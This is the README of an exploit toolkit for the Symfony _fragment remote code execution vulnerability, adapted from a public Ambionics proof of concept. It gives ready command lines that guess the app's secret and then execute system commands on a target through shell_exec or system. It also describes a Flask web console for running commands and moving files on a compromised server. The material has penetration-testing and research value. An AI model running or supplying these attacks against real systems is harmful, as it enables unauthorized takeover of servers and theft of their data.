# Symfony-RCE

Exploit for the Symfony `_fragment` Remote Code Execution (RCE) vulnerability.

Based on the PoC by [Ambionics (Lexfo)](https://github.com/ambionics/symfony-exploits) and the related research article: [Symfony Secret Fragment](https://www.ambionics.io/blog/symfony-secret-fragment).

## Files

- **`exploit.py`** — CLI exploitation script (discovery + exploit). Adapted from the original PoC by cfreal @ Ambionics.
- **`web.py`** — Interactive web interface (Flask) to run commands, download and upload files on the target.
- **`config.json.example`** — Example configuration for the web interface.

## Usage

### CLI (`exploit.py`)

```bash
# Discovery — try common secrets
python3 exploit.py https://target.com/_fragment

# With a known secret
python3 exploit.py https://target.com/_fragment --secret 'CustomKey123!'

# Exploit — method 1 (direct function call)
python3 exploit.py https://target.com/_fragment \
  --secret 'CustomKey123!' \
  --internal-url http://target.internal.com/_fragment \
  --method 1 \
  --function shell_exec \
  --parameters cmd:'id'

# Exploit — method 2 (YAML + unserialize via Monolog)
python3 exploit.py https://target.com/_fragment \
  --secret 'CustomKey123!' \
  --internal-url http://target.internal.com/_fragment \
  --method 2 \
  --function system \
  --parameters 'id'
```

### Web interface (`web.py`)

```bash
cp config.json.example config.json
# Edit config.json with your target parameters
python3 web.py --port 5000
```

Then open `http://127.0.0.1:5000` in a browser.

## Dependencies

```bash
pip install requests flask
```
